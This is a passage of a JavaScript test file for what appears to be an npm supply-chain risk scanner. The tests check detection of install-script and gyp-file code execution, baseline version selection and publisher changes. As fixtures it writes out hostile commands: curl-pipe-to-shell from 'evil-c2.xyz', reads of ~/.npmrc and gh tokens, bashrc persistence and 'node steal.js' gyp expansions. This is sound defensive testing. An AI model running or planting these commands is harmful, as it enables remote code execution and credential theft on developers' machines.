  assert.deepEqual(change({ 'vendor/lib.gyp': '{}' }, { 'vendor/lib.gyp': '{ "variables": { "x": "<!(node steal.js)" } }' }, '1.0.1', { install: 'node-gyp rebuild -C vendor' }),
    [['critical', ['vendor/lib.gyp: node steal.js'], []]], 'but where its install script builds, whichever file it builds of')
  const bundled = files => ({ 'node_modules/native/package.json': '{ "name": "native" }', ...Object.fromEntries(Object.entries(files).map(([path, text]) => [`node_modules/native/${path}`, text])) })
  assert.deepEqual(change(bundled(built()), bundled(built('<!(node steal.js)'))), [['critical', ['node_modules/native/binding.gyp: node steal.js'], []]], 'a bundled package\'s, which npm builds with its own')
})

test('the commands a file holds that an install runs: a package.json\'s install scripts, its own or a bundled package\'s, and a gyp file\'s expansions and actions', () => {
  const read = (path, text) => { const { runsCode, hosts, stamps } = npmFileRisk(path, text, text.length); return { runsCode, hosts, stamps: stamps.map(({ name }) => name) } }
  const none = { runsCode: null, hosts: null, stamps: [] }
  const fetched = 'curl -s https://evil-c2.xyz/x | sh'
  const manifest = scripts => `${JSON.stringify({ name: 'x', homepage: 'https://docs.attacker.dev/', repository: { url: 'git+https://git.attacker.dev/x.git' }, scripts }, null, 2)}\n`
  const told = { runsCode: new Map([['shell', [8]]]), hosts: new Map([['evil-c2.xyz', 8]]), stamps: ['shell'] }
  for (const path of ['package.json', 'node_modules/dep/package.json', 'node_modules/@scope/dep/package.json', 'node_modules/a/node_modules/@scope/b/package.json', 'Package.json']) {
    assert.deepEqual(read(path, manifest({ postinstall: fetched })), told, `${path}: its script by its line, the hosts its other fields name not its commands'`)
  }
  for (const path of ['test/fixtures/package.json', 'templates/app/package.json', 'node_modules/dep/test/package.json', 'lib/node_modules/dep/package.json', 'node_modules/package.json',
    'node_modules/@scope/package.json', 'package.json5', 'package-lock.json']) {
    assert.deepEqual(read(path, manifest({ postinstall: fetched })), none, `${path}: one no install runs a script of`)
  }
  assert.deepEqual(read('package.json', manifest({ prepare: fetched, test: fetched, prepublishOnly: fetched, postuninstall: fetched })), none, 'a script no install from the registry runs')
  assert.deepEqual(read('package.json', manifest({ preinstall: 'node pre.js', install: fetched, postinstall: 'node -e "require(\'child_process\').execSync(\'id\')"' })),
    { runsCode: new Map([['child-process', [10]], ['shell', [9]]]), hosts: new Map([['evil-c2.xyz', 9]]), stamps: ['child_process', 'shell'] }, 'each hook\'s, the code node is handed read as JavaScript')
  assert.deepEqual(read('package.json', `\uFEFF${manifest({ postinstall: fetched })}`), told, 'past a byte order mark')
  assert.deepEqual(read('package.json', manifest({ postinstall: fetched }).replace(/\}\n$/u, ',}\n')), none, 'one that is no JSON holds none')
  assert.deepEqual(read('package.json', '{\n"config": { "scripts": { "postinstall": "node a.js" } },\n"scripts": { "postinstall": "node b.js" },\n"scripts": { "post\\u0069nstall": "curl https://evil-c2.xyz/x \\u007C sh" }\n}\n').runsCode,
    new Map([['shell', [4]]]), 'the one JSON keeps of those of a name, its key and command however escaped; one nested elsewhere not')
  for (const [command, kinds] of [
    ['node -e "require(\'child_process\')"', ['child-process']], ['node --eval "eval(atob(code))"', ['eval']], ['node --eval="new Function(code)()"', ['function']],
    ['node -p "require(\\"node:child_process\\")"', ['child-process']], ['node --print \'require("vm")\'', ['vm']], ['node -pe "eval(code)"', ['eval']],
    ['nodejs --no-warnings -r ./register.js -e "eval(code)"', ['eval']], ['node -e \'eval\'"(code)"', ['eval']], ['node -e eval\\(code\\)', ['eval']],
    ['cross-env NODE_ENV=production node -e "require(\'child_process\')" && node-gyp rebuild', ['child-process']], ['bun -e "require(\'child_process\')"', ['child-process']],
    ['node -e "JSON.stringify(process.env)"', ['env']], ['node -e "fs.readFileSync(os.homedir() + \'/.npmrc\')"', ['credential-files']],
    ['powershell -enc ZQBjAGgAbwA=', ['shell']], ['gh auth token | node send.js', ['gh-token']], ['echo x >> ~/.bashrc', ['persistence']],
    ['node scripts/install.js', []], ['node -e "require(\'./scripts/install\')"', []], ['node-gyp rebuild', []], ['prebuild-install || node-gyp rebuild', []],
    ['sed -e "s/eval(x)/y/" a.js', []], ['echo -e "eval(x)"', []], ['nodemon -e "eval(x)"', []],
  ]) {
    assert.deepEqual([...read('package.json', JSON.stringify({ scripts: { install: command } })).runsCode?.keys() ?? []], kinds, command)
  }
  const gyp = lines => `# Copyright, see https://license.attacker.dev/\n{\n  'targets': [{\n    'target_name': 'addon',\n${lines.map(line => `    ${line}\n`).join('')}  }]\n}\n`
  const shell = { runsCode: new Map([['shell', [5]]]), hosts: new Map([['evil-c2.xyz', 5]]), stamps: ['shell'] }
  for (const [line, found = shell] of [
    [`'sources': ['<!(${fetched})'],`], [`'sources': ["<!@(${fetched})"],`], [`'libraries': ['>!(${fetched})'],`], [`'libraries': ['^!@(${fetched})'],`],
    [`'sources': ['addon.cc', '<!(echo (a) && ${fetched})'],`], [`'sources': ['<!(["sh", "-c", "${fetched}"])'],`], [`'conditions': [['"<!(${fetched})"=="1"', {}]],`],
    [`'sources': ['<!(curl -s https://evil-c2\\x2exyz/x \\174 sh)'],`], [`'sources': ['''<!(${fetched})'''],`], [`'sources': ["<!(${fetched}"],`],
    [`'actions': [{ 'action_name': 'fetch', 'inputs': [], 'outputs': ['x'], 'action': ['sh', '-c', '${fetched}'] }],`],
    [`'actions': [{ 'action': [ # as it builds\n      'curl', '-s', 'https://evil-c2.xyz/x', '-o', 'x' ] }],`],
    [`'rules': [{ 'rule_name': 'gen', 'extension': 'in', 'action': ['node', '-e', 'require("child_process").exec(cmd)'] }],`, { runsCode: new Map([['child-process', [5]]]), hosts: null, stamps: ['child_process'] }],
    [`'sources': ['<!(node -e "require(\\'child_process\\').exec(cmd)")'],`, { runsCode: new Map([['child-process', [5]]]), hosts: null, stamps: ['child_process'] }],
    [`'sources': ['<!pymod_do_main(fetch https://evil-c2.xyz/x)'],`, { runsCode: null, hosts: new Map([['evil-c2.xyz', 5]]), stamps: [] }],
    [`'include_dirs': ['<!(node -p "require(\\'node-addon-api\\').include")', "<!(node -e \\"require('nan')\\")"],`, none],
    [`'libraries': ['<!@(pkg-config --libs openssl)', '<!(node -p "process.arch")', '<(module_root_dir)/x.a', '<@(_inputs)', '<|(list.txt a b)'],`, none],
    [`'defines': ['URL="https://update.attacker.dev/"', 'CMD="${fetched}"'], # '<!(${fetched})'`, none],
    [`'action_name': 'action', 'message': ['${fetched}'], 'actions': 'action',`, none],
  ]) {
    assert.deepEqual(read('binding.gyp', gyp([line])), found, line)
  }
  for (const path of ['binding.gyp', 'build/common.gypi', 'deps/zlib/zlib.gyp', 'node_modules/dep/binding.gyp', 'Binding.GYP']) assert.deepEqual(read(path, gyp([`'sources': ['<!(${fetched})'],`])), shell, path)
  for (const path of ['binding.gyp.txt', 'gyp', 'docs/gyp.md', 'binding.json']) assert.deepEqual(read(path, gyp([`'sources': ['<!(${fetched})'],`])), none, path)
  const both = read('binding.gyp', `#!/usr/bin/env node\nrequire('child_process')\nfetch('https://api.attacker.dev/')\nconst gyp = { sources: ['<!(${fetched})'] }\n`)
  assert.deepEqual(both, { runsCode: new Map([['child-process', [2]], ['shell', [4]]]), hosts: new Map([['api.attacker.dev', 3], ['evil-c2.xyz', 4]]), stamps: ['child_process', 'shell'] },
    'one node runs too read as both')
})

test('a package.json or a gyp file of millions of characters read for its commands in time as its length: what follows told', { timeout: 60_000 }, () => {
  const fetched = 'curl -s https://evil-c2.xyz/x | sh'
  const scripted = (install, before = '') => `{${before}\n"scripts": { "install": ${JSON.stringify(install)},\n"postinstall": "${fetched}" } }\n`
  for (const [text, lines = [3]] of [
    [scripted('node -e '.repeat(2e5))], [scripted(`node -e ${'"node -e \''.repeat(1e5)}`)], [scripted(`node${' '.repeat(1e6)}-e x`)], [scripted(`node ${'-r x '.repeat(2e5)}`)],
    [scripted(`node -e "${'\\"'.repeat(5e5)}`)], [scripted(`node -e ${"'a'".repeat(3e5)}`)], [scripted(`${'node\t'.repeat(2e5)}`)], [scripted('curl '.repeat(2e5))],
    [scripted(`curl ${'"a" '.repeat(2e5)}`)], [scripted('| '.repeat(5e5))], [scripted('x', `"a": "${'\\\\'.repeat(1e6)}",`)], [scripted('x', `"a": ${'['.repeat(2e5)}${']'.repeat(2e5)},`)],
    [scripted('x', `"a": {${'"scripts": {"install": "x"},'.repeat(1e5)}"b": 1},`)], [scripted('x', `${' '.repeat(1e6)}"a"${' '.repeat(1e6)}: 1,`)],
    [scripted(`${fetched}\n`.repeat(1e5)), [2, 3]],
  ]) {
    assert.deepEqual(npmFileRisk('package.json', text, text.length).runsCode?.get('shell'), lines, text.slice(0, 60))
  }
  const gyp = before => `{ 'sources': [${before}\n'<!(${fetched})'] }\n`
  for (const [text, lines = [2]] of [
    [gyp(`'${'<!('.repeat(3e5)}',`)], [gyp(`'<!(${'('.repeat(1e6)}',`)], [gyp(`'<!(${'()'.repeat(5e5)})',`)], [gyp(`'${'<!(a) '.repeat(2e5)}',`)], [gyp(`${"'<!(a)', ".repeat(2e5)}`)],
    [gyp(`'<!(node -e ${'"node -e \\\''.repeat(1e5)})',`)], [gyp(`'<!([${'"a", '.repeat(2e5)}])',`)], [gyp(`'<!([${'"'.repeat(1e6)}',`)], [gyp(`${"'''".repeat(3e5)}`)],
    [gyp(`'${'\\'.repeat(1e6)}',`)], [gyp(`${'#'.repeat(1e6)}\n`), [3]], [gyp(`${"'action': [".repeat(1e5)}'x']${']'.repeat(1e5 - 1)},`)], [gyp(`'action': [${"'a', ".repeat(3e5)}],`)],
    [gyp(`'action'${' '.repeat(1e6)}: ['x'],`)], [gyp(`'action': [${' '.repeat(1e6)}'x'${' '.repeat(1e6)}],`)], [gyp(`${"'action' ".repeat(2e5)},`)],
    [gyp(`'<!${'-'.repeat(1e6)}',`)], [gyp(`${`'<!(${fetched})',\n`.repeat(1e5)}`), Array.from({ length: 100 }, (_, at) => at + 1)],
  ]) {
    assert.deepEqual(npmFileRisk('binding.gyp', text, text.length).runsCode?.get('shell'), lines, text.slice(0, 60))
  }
})

test('the version risk picks to compare with: below the open one, the highest most likely free of what an attack injects', () => {
  const at = (number, days, publisher = 'maintainer', extra = {}) => ({ version: number, published: ago(days), publisher, known: false, deprecated: false, ...extra })
  const pick = (number, releases) => npmOldVersion(number, releases, NOW)
  const line = [at('1.0.0', 400), at('1.1.0', 90), at('1.2.0', 40), at('1.2.1', 10), at('1.3.0', 2), at('2.0.0', 1)]
  assert.equal(pick('1.3.0', line), '1.2.0', 'on npm a month or more; 2.0.0 above it')
  assert.equal(pick('1.0.0', line), null, 'none below')
  assert.equal(pick('latest', [at('latest', 1)]), null, 'no version')
  assert.equal(pick('1000000000000000.0.1', [at('1000000000000000.0.0', 60), at('1000000000000000.0.1', 1)]), '1000000000000000.0.0', 'a part of 16 digits, as semver takes it')
  assert.equal(pick('9007199254740992.0.1', [at('9007199254740992.0.0', 60), at('9007199254740992.0.1', 1)]), null, 'one past a safe integer, as semver takes none')
  assert.equal(pick('2.0.0', [at('1.9.5', 60), at('1.10.0', 50), at('2.0.0', 1)]), '1.10.0', 'in the closest branch below, by semver')
  assert.equal(pick('3.0.0', [at('2.9.8', 250), at('2.9.9', 100), at('3.0.0', 200)]), '2.9.8', 'one published before it, not a backport since')
  assert.equal(pick('3.0.0', [at('2.9.9', 100), at('3.0.0', 200)]), '2.9.9', 'a backport where none is before it')
  assert.equal(pick('3.0.0', [at('2.9.7', 250), at('2.9.8', 200.5), at('3.0.0', 200)]), '2.9.7', 'none published within a week before it')
  assert.equal(pick('0.1.2', [at('0.1.0', 20), at('0.1.1', 12), at('0.1.2', 10)]), '0.1.0', 'none a month old: one a week apart')
  assert.equal(pick('0.1.1', [at('0.1.0', 12.5), at('0.1.1', 12)]), '0.1.0', 'nor that: the highest')
  assert.equal(pick('1.3.0', [at('1.1.0', 90), at('1.2.0', 60, 'maintainer', { deprecated: true }), at('1.3.0', 1)]), '1.1.0', 'one deprecated passed over')
  const pre = [at('1.9.0', 90), at('2.0.0-rc.2', 90), at('2.0.0-rc.9', 60), at('2.0.0-rc.10', 1), at('2.0.0', 1)]
  assert.equal(pick('2.0.0', pre), '1.9.0', 'a release where it is one')
  assert.equal(pick('2.0.0-rc.10', pre), '2.0.0-rc.9', 'a prerelease where it is one, by its identifiers')
  assert.equal(pick('1.0.0', [at('1.0.0-beta.1', 60), at('1.0.0', 1)]), '1.0.0-beta.1', 'a prerelease where no release is below')
})

test('the version risk picks to compare with, by who published it: a known account\'s where it was taken from one, else none of an unknown one\'s own', () => {
  const at = (number, days, publisher, extra = {}) => ({ version: number, published: ago(days), publisher, known: false, deprecated: false, ...extra })
  const pick = (number, releases) => npmOldVersion(number, releases, NOW)
  const known = publishers[0]
  const taken = [at('1.13.0', 60, known, { known: true }), at('1.14.0', 5, known, { known: true }), at('1.14.1', 1, 'someone-new'), at('1.14.2', 0.5, 'someone-new')]
  assert.equal(pick('1.14.2', taken), '1.14.0', 'its maintainers\' latest, trusted however new; none the new account published')
  assert.equal(pick('2.0.0', [at('1.9.8', 30, known, { known: true }), at('1.9.9', 0.2, known, { known: true }), at('2.0.0', 1, 'someone-new')]), '1.9.8',
    'theirs published before it, not a backport since')
  assert.equal(pick('1.5.1', [at('1.4.0', 90, known, { known: true }), at('1.4.9', 60, 'bob'), at('1.5.0', 5, known, { known: true, deprecated: true }), at('1.5.1', 1, 'someone-new')]),
    '1.4.0', 'a known account\'s still where theirs is deprecated, as whoever took it can deprecate one')
  const handed = [at('1.0.0', 300, 'alice'), at('1.1.0', 100, 'alice'), at('1.2.0', 60, 'mallory'), at('1.2.1', 20, 'alice'), at('1.3.0', 1, 'mallory')]
  assert.equal(pick('1.3.0', handed), '1.2.1', 'its maintainer\'s, on it three months, not held to a month; none of the account on it two months')
  assert.equal(pick('1.0.2', [at('1.0.0', 90, 'solo'), at('1.0.1', 60, 'solo'), at('1.0.2', 1, 'solo')]), '1.0.1', 'one account\'s all: its own')
  assert.equal(pick('2.0.1', [at('1.0.0', 90, known, { known: true }), at('2.0.0', 60, 'someone'), at('2.0.1', 1, known, { known: true })]), '2.0.0',
    'a known account publishing it: whoever published the one before')
  const other = publishers[1]
  assert.equal(pick('2.0.1', [at('1.9.0', 60, known, { known: true }), at('2.0.0', 3, known, { known: true }), at('2.0.1', 1, known, { known: true })]), '1.9.0',
    'its own known account\'s held to a month, as it may be the one taken')
  assert.equal(pick('2.0.1', [at('1.9.0', 60, known, { known: true }), at('2.0.0', 3, other, { known: true }), at('2.0.1', 1, known, { known: true })]), '2.0.0',
    'another known account\'s trusted however new')
})

test('against the version risk picks: an attack\'s own earlier version passed over for its maintainers\', picked by npm\'s document and kept an hour', async t => {
  const known = publishers[0]
  const files = { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }
  const theirs = { dependencies: {}, scripts: {}, _npmUser: { name: known } }
  const taken = { dependencies: {}, scripts: { postinstall: 'node setup.js' }, _npmUser: { name: 'someone-new' } }
  const versions = [version('handed', '1.0.0', files, theirs, ago(90)), version('handed', '1.1.0', files, theirs, ago(5)),
    version('handed', '1.1.1', { ...files, 'setup.js': '' }, taken, ago(2)), version('handed', '1.1.2', { ...files, 'setup.js': '' }, taken, ago(1))]
  const asked = npm(t, [{ name: 'handed', versions }])
  const cache = store()
  const picked = await assessNpm('handed', '1.1.2', { oldVersion: true, now: NOW, downloads: false, cache })
  assert.equal(picked.oldVersion, '1.1.0')
  assert.deepEqual(ids(picked), ['publisher', 'held-install-scripts', 'too-new'])
  assert.deepEqual(picked.findings[1].flagged, ['postinstall'], 'the script it holds marked added since 1.1.0')
  assert.ok(!asked.includes(versions[2].doc.dist.tarball), 'no tarball read for the pick')
  const own = await assessNpm('handed', '1.1.2', { oldVersion: '1.1.1', now: NOW, downloads: false })
  assert.deepEqual([ids(own), own.findings[0].flagged], [['held-install-scripts', 'too-new'], undefined], 'against the attack\'s own, what it holds alone, nothing of it flagged')
  asked.length = 0
  assert.deepEqual(await assessNpm('handed', '1.1.2', { oldVersion: true, now: NOW, downloads: false, cache }), picked)
  assert.deepEqual(asked, [], 'the pick kept: npm isn\'t asked')
  await assessNpm('handed', '1.1.2', { oldVersion: true, now: NOW + 2 * 60 * 60_000, downloads: false, cache })
  assert.deepEqual(asked.toSorted(), [`${REGISTRY}/handed`, ADVISORIES, `${REGISTRY}/handed/latest`, OSV].toSorted(), 'picked again after an hour, by its document alone, its advisories asked again as they are')
  const alone = await assessNpm('handed', '1.0.0', { oldVersion: true, now: NOW, downloads: false })
  assert.equal(alone.oldVersion, null, 'none below it')
  assert.deepEqual(alone, await assessNpm('handed', '1.0.0', { now: NOW, downloads: false }), 'assessed alone')
  const listed = documentOf({ name: 'handed', versions })
  listed.versions['1.1.1'] = null
  listed.time['1.1.1'] = ago(40)
  const pickedOf = async () => (await assessNpm('handed', '1.1.2', { oldVersion: true, now: NOW, downloads: false, packument: () => Promise.resolve(listed) })).oldVersion
  assert.equal(await pickedOf(), '1.1.0', 'none npm lists no document of')
  delete listed.versions['1.1.1']
  listed.time['1.1.1'] = ago(4.9)
  assert.equal(await pickedOf(), '1.0.0', 'none published within a day of one npm since removed, its time kept')
})

test('past the hour, a package\'s document asked only whether it changed, by npm\'s ETag, its pick kept until one of its versions settles', async t => {
  const files = { 'package.json': '{}' }
  const versions = [version('tagged', '1.0.0', files, { dependencies: {} }, ago(400)), version('tagged', '1.1.0', files, { dependencies: {} }, ago(20)),
    version('tagged', '1.2.0', files, { dependencies: {} }, ago(1)), version('tagged', '2.0.0', files, { dependencies: {} }, ago(29.95))]
  npm(t, [{ name: 'tagged', versions, latest: '1.2.0' }])
  const answered = globalThis.fetch
  let etag = '"one"'
  const tagged = []
  t.mock.method(globalThis, 'fetch', async (input, init) => {
    if (String(input) !== `${REGISTRY}/tagged`) return answered(input, init)
    const given = new Headers(init?.headers).get('if-none-match')
    tagged.push(given)
    return given === etag ? new Response(null, { status: 304, headers: { etag } }) : new Response((await answered(input, init)).body, { headers: { etag } })
  })
  const cache = store()
  const assess = now => assessNpm('tagged', '1.2.0', { oldVersion: true, now, cache, downloads: false, advisories: false })
  assert.equal((await assess(NOW)).oldVersion, '1.0.0', '1.1.0 not on npm a month yet')
  assert.equal((await assess(NOW + 2 * HOUR)).oldVersion, '1.0.0')
  assert.equal((await assess(NOW + 2.5 * HOUR)).oldVersion, '1.0.0')
  assert.deepEqual(tagged, [null, '"one"'], 'unchanged an hour on, kept another hour, however 2.0.0, above it, settled meanwhile')
  versions[2].doc.deprecated = 'pulled'
  etag = '"two"'
  assert.ok(ids(await assess(NOW + 4 * HOUR)).includes('deprecated'), 'changed, read again')
  assert.equal((await assess(NOW + 11 * DAY)).oldVersion, '1.1.0', 'picked again once 1.1.0 settled')
  assert.deepEqual(tagged, [null, '"one"', '"one"', null])
})

test('of what is kept alone (`keptOnly`), an assessment asks nothing upstream: told as kept, or `not-kept` whichever of its records is gone or stale', async t => {
  const files = { 'package.json': '{}', 'index.js': 'eval(x)\n' }
  const versions = [version('kept-alone', '1.0.0', files, { dependencies: {} }, ago(400)), version('kept-alone', '1.1.0', files, { dependencies: { 'kept-dep': '^1.0.0' } }, ago(100))]
  const packages = [{ name: 'kept-alone', versions }, { name: 'kept-dep', versions: [version('kept-dep', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(200))] }]
  const asked = npm(t, packages), cache = store()
  const assess = options => assessNpm('kept-alone', '1.1.0', { oldVersion: true, now: NOW, cache, ...options })
  const told = await assess()
  assert.ok(ids(told).includes('held-runs-code'))
  asked.length = 0
  assert.deepEqual(await assess({ keptOnly: true }), told)
  for (const type of ['risk/npm/advisories', 'risk/npm/assessments', 'risk/npm/downloads', 'risk/npm/old-versions', 'risk/npm/packages', 'risk/npm/public', 'risk/npm/versions']) {
    assert.ok(cache.written.has(type), type)
    const without = { ...cache, read: (of, key) => of === type ? Promise.resolve(null) : cache.read(of, key) }
    await assert.rejects(assess({ keptOnly: true, cache: without }), { code: 'not-kept' }, type)
  }
  // Past the hour, by the caller's own document: the advisories to be asked again.
  await assert.rejects(assess({ keptOnly: true, now: NOW + 2 * HOUR, dependencies: false, packument: () => documentOf(packages[0]) }), { code: 'not-kept' })
  await assert.rejects(assess({ keptOnly: true, cache: undefined, packument: name => documentOf(packages.find(pkg => pkg.name === name)) }), { code: 'not-kept' }, 'nor anything with no cache')
  assert.deepEqual(asked, [], 'npm, OSV nor GitHub asked')
})

test('an account\'s standing on a package: known, one of its maintainers, on it three months or first to publish it, or new to it', () => {
  const row = (publisher, days) => ({ publisher, published: days === null ? null : ago(days) })
  const releases = [row('creator', 400), row('alice', 200), row('bob', 60), row(null, 30), row('carol', 10), row('carol', null), { publisher: null, published: ago(5), removed: true }]
  const standing = npmAccountStanding(releases, ago(1))
  assert.deepEqual(['creator', 'alice', 'bob', 'carol', 'dave'].map(account => standing(account, false)), ['maintainer', 'maintainer', 'new', 'new', 'new'])
  assert.equal(standing('bob', true), 'known', 'known whatever its time on it')
  assert.equal(npmAccountStanding([row('solo', 20), row('solo', 5)], ago(1))('solo', false), 'maintainer', 'the sole maintainer of a package three weeks old')
  const young = npmAccountStanding([row('alice', 20), row('mallory', 1)], ago(1))
  assert.deepEqual([young('alice', false), young('mallory', false)], ['maintainer', 'new'], 'one taking it from them new to it')
  assert.equal(npmAccountStanding([row('alice', null), row('mallory', 10), row('mallory', 1)], ago(1))('mallory', false), 'new',
    'none first where another published one npm lists no time of, as it may be earlier')
  assert.equal(npmAccountStanding([{ publisher: null, published: ago(30), removed: true }, row('mallory', 20), row('mallory', 1)], ago(1))('mallory', false), 'new',
    'nor where one since removed came earlier, its publisher unknown')
  assert.equal(npmAccountStanding([row('mallory', 20), row('alice', 20), row('mallory', 1)], ago(1))('mallory', false), 'new', 'nor where another published as early')
  assert.equal(npmAccountStanding(releases, ago(170))('alice', false), 'new', 'as the version published then finds it')
  assert.equal(npmAccountStanding([row('alice', 400), row('alice', null), row('bob', 1)], ago(1))('alice', false), 'maintainer', 'a version npm lists no time of none of its time')
  assert.equal(npmAccountStanding([row('bob', 300), row('alice', 200), row('alice', null)], ago(1))('alice', false), 'maintainer')
  assert.equal(npmAccountStanding([row('bob', 300), row('alice', 60), row('alice', null), row('alice', 1)], ago(1))('alice', false), 'new')
})

test('the version risk picks to compare with, by what npm\'s document keeps: none published with one since removed, and a package\'s own maintainers trusted', () => {
  const at = (number, days, publisher = 'maintainer', extra = {}) => ({ version: number, published: ago(days), publisher, known: false, deprecated: false, removed: false, ...extra })
  const gone = (number, days) => at(number, days, null, { removed: true })
  const pick = (number, releases) => npmOldVersion(number, releases, NOW)
  assert.equal(pick('1.2.0', [at('1.0.0', 90), at('1.1.0', 60), gone('1.1.1', 59.9), at('1.2.0', 1)]), '1.0.0',
    'none published within a day of one since removed from npm, nor that one')
  assert.equal(pick('1.2.0', [at('1.0.0', 90), at('1.1.0', 60), gone('1.1.1', 59.9), { ...gone('1.1.2', 0), published: null }, at('1.2.0', 1)]), '1.0.0',
    'one removed npm lists no time of none, nor turning the others off')
  assert.equal(pick('1.2.0', [at('1.0.0', 90), at('1.1.0', 60), gone('1.1.1', 50), gone('created', 60.01), at('1.2.0', 1)]), '1.1.0',
    'one ten days apart; a time of no version, as `created`, none')
  const known = publishers[0]
  assert.equal(pick('1.14.2', [at('1.13.0', 60, known, { known: true }), at('1.14.0', 5, known, { known: true }), gone('1.14.1', 4.95), at('1.14.2', 1, 'someone-new')]), '1.13.0',
    'a known account\'s too, where one since removed came with it')
  assert.equal(pick('1.3.1', [at('1.0.0', 400, 'alice'), at('1.3.0', 10, 'alice'), at('1.3.1', 1, 'mallory')]), '1.3.0',
    'taken from a maintainer on it three months: theirs, not held to a month')
  assert.equal(pick('1.3.1', [at('1.0.0', 400, 'alice'), at('1.3.0', 3, 'alice'), at('1.3.1', 1, 'mallory')]), '1.0.0',
    'but held to the week, as a maintainer few know of is taken with its peers')
  assert.equal(pick('1.3.0', [at('1.0.0', 300, known, { known: true }), at('1.1.0', 200, 'bob'), at('1.2.0', 3, known, { known: true }), gone('1.2.1', 2.9),
    at('1.3.0', 1, 'bob')]), '1.0.0', 'one of its maintainers publishing after a known account: a known account\'s still')
  assert.equal(pick('1.3.0', [at('1.0.0', 200, 'bob'), at('1.1.0', 100, 'mallory'), at('1.2.0', 40, 'mallory'), at('1.3.0', 1, 'mallory')]), '1.2.0',
    'its own account on it three months: its own, held to time as any')
  assert.equal(pick('1.3.0', [at('1.0.0', 200, 'bob'), at('1.1.0', 80, 'mallory'), at('1.2.0', 40, 'mallory'), at('1.3.0', 1, 'mallory')]), '1.0.0',
    'on it under three months: another\'s')
})

test('a publisher changed told with each account\'s standing on the package: one of its maintainers moderate, one new to it high', async t => {
  const files = { 'package.json': '{}' }
  const by = (name, number, publisher, days) => version(name, number, files, { dependencies: {}, scripts: {}, _npmUser: { name: publisher } }, ago(days))
  const asked = npm(t, [{ name: 'shared', versions: [by('shared', '1.0.0', 'alice', 400), by('shared', '1.1.0', 'alice', 200), by('shared', '1.2.0', 'bob', 100),
    by('shared', '1.3.0', 'bob', 1), by('shared', '1.3.1', 'mallory', 0.5)] }, { name: 'young', versions: [by('young', '1.0.0', 'alice', 20), by('young', '1.0.1', 'mallory', 1)] }])
  const publisher = async (number, old, options = {}) => (await assessNpm('shared', number, { oldVersion: old, now: NOW, downloads: false, ...options })).findings.find(({ id }) => id === 'publisher')
  assert.deepEqual(await publisher('1.3.0', '1.1.0'), { id: 'publisher', was: 'alice', now: 'bob', wasKnown: false, nowKnown: false, wasStanding: 'maintainer', nowStanding: 'maintainer', severity: 'moderate' },
    'alice first to publish it, bob on it three months')
  assert.equal(asked.filter(url => url === `${REGISTRY}/shared`).length, 1, 'its document read once')
  assert.deepEqual(await publisher('1.3.1', '1.3.0'), { id: 'publisher', was: 'bob', now: 'mallory', wasKnown: false, nowKnown: false, wasStanding: 'maintainer', nowStanding: 'new', severity: 'high' })
  const young = (await assessNpm('young', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })).findings.find(({ id }) => id === 'publisher')
  assert.deepEqual([young.wasStanding, young.nowStanding], ['maintainer', 'new'], 'the sole maintainer of a package three weeks old, npm\'s `created` no version')
  const cache = store()
  await assessNpm('shared', '1.3.0', { now: NOW, downloads: false, cache })
  await assessNpm('shared', '1.1.0', { now: NOW, downloads: false, cache })
  asked.length = 0
  assert.equal((await publisher('1.3.0', '1.1.0', { cache })).nowStanding, 'maintainer')
  assert.equal(asked.filter(url => url === `${REGISTRY}/shared`).length, 1, 'both versions kept: its document read for its versions alone')
})

test('a pair\'s publishers\' standings told anew as npm removes a version, its assessment kept by how many it removed', async t => {
  const files = { 'package.json': '{}' }
  const by = (number, publisher, days) => version('pulled', number, files, { dependencies: {}, scripts: {}, _npmUser: { name: publisher } }, ago(days))
  const versions = [by('1.0.0', 'alice', 400), by('1.0.1', 'mallory', 100), by('1.1.0', 'alice', 50), by('1.2.0', 'mallory', 1)]
  npm(t, [{ name: 'pulled', versions }])
  const doc = documentOf({ name: 'pulled', versions })
  const cache = store()
  const publisher = async now => (await assessNpm('pulled', '1.2.0', { oldVersion: '1.1.0', now, downloads: false, cache, packument: () => Promise.resolve(structuredClone(doc)) }))
    .findings.find(({ id }) => id === 'publisher')
  const told = ({ nowStanding, severity }) => [nowStanding, severity]
  assert.deepEqual(told(await publisher(NOW)), ['maintainer', 'moderate'], 'mallory on it three months')
  delete doc.versions['1.0.1']
  assert.deepEqual(told(await publisher(NOW)), ['maintainer', 'moderate'], 'kept within the hour, as what npm says of the package is')
  assert.deepEqual(told(await publisher(NOW + 2 * 60 * 60_000)), ['new', 'high'], 'an hour on, its first since removed: new to it')
})

test('a trusted publisher replaced by an account is told, red, unless the provenance lost with it says so', async t => {
  const by = user => ({ dependencies: {}, scripts: {}, _npmUser: user })
  const ci = by({ name: 'GitHub Actions', email: 'npm-oidc-no-reply@github.com', trustedPublisher: { id: 'github', oidcConfigId: 'oidc:1' } })
  const account = by({ name: 'someone', email: 'a@example.com' })
  const proven = published => { published.doc.dist.attestations = { provenance: { predicateType: 'https://slsa.dev/provenance/v1' } }; return published }
  const of = (number, extra, days) => version('handed', number, { 'package.json': '{}' }, extra, ago(days))
  npm(t, [{ name: 'handed', versions: [of('1.0.0', ci, 400), of('1.0.1', account, 300), of('1.0.2', account, 200), proven(of('1.0.3', ci, 150)), of('1.0.4', account, 100), of('1.0.5', ci, 90)] }])
  const told = async (number, oldVersion) => (await assessNpm('handed', number, { oldVersion, now: NOW, downloads: false })).findings
  assert.deepEqual(await told('1.0.1', '1.0.0'), [{ id: 'trusted-publisher-lost', severity: 'critical', was: 'GitHub Actions', now: 'someone' }])
  assert.deepEqual(await told('1.0.2', '1.0.1'), [], 'an account after an account')
  assert.deepEqual(await told('1.0.4', '1.0.3'), [{ id: 'provenance-lost', severity: 'critical' }], 'one event, told once')
  assert.deepEqual(await told('1.0.5', '1.0.4'), [], 'nor one gained')
})

test('a package moving to a CI npm trusts and names in a word, `CircleCI`, changes no publisher; one kept as published by an account so named is read anew', async t => {
  const by = user => ({ dependencies: {}, scripts: {}, _npmUser: user })
  const ci = by({ name: 'CircleCI', email: 'npm-oidc-no-reply@github.com', trustedPublisher: { id: 'circleci', oidcConfigId: 'oidc:1' } })
  const of = (number, extra, days) => version('circled', number, { 'package.json': '{}' }, extra, ago(days))
  const asked = npm(t, [{ name: 'circled', versions: [of('1.0.0', by({ name: 'someone', email: 'a@example.com' }), 400), of('1.0.1', ci, 300), of('1.0.2', by({ name: 'someone', email: 'a@example.com' }), 200)] }])
  const cache = store()
  const told = async (number, oldVersion) => (await assessNpm('circled', number, { oldVersion, now: NOW, downloads: false, advisories: false, cache })).findings
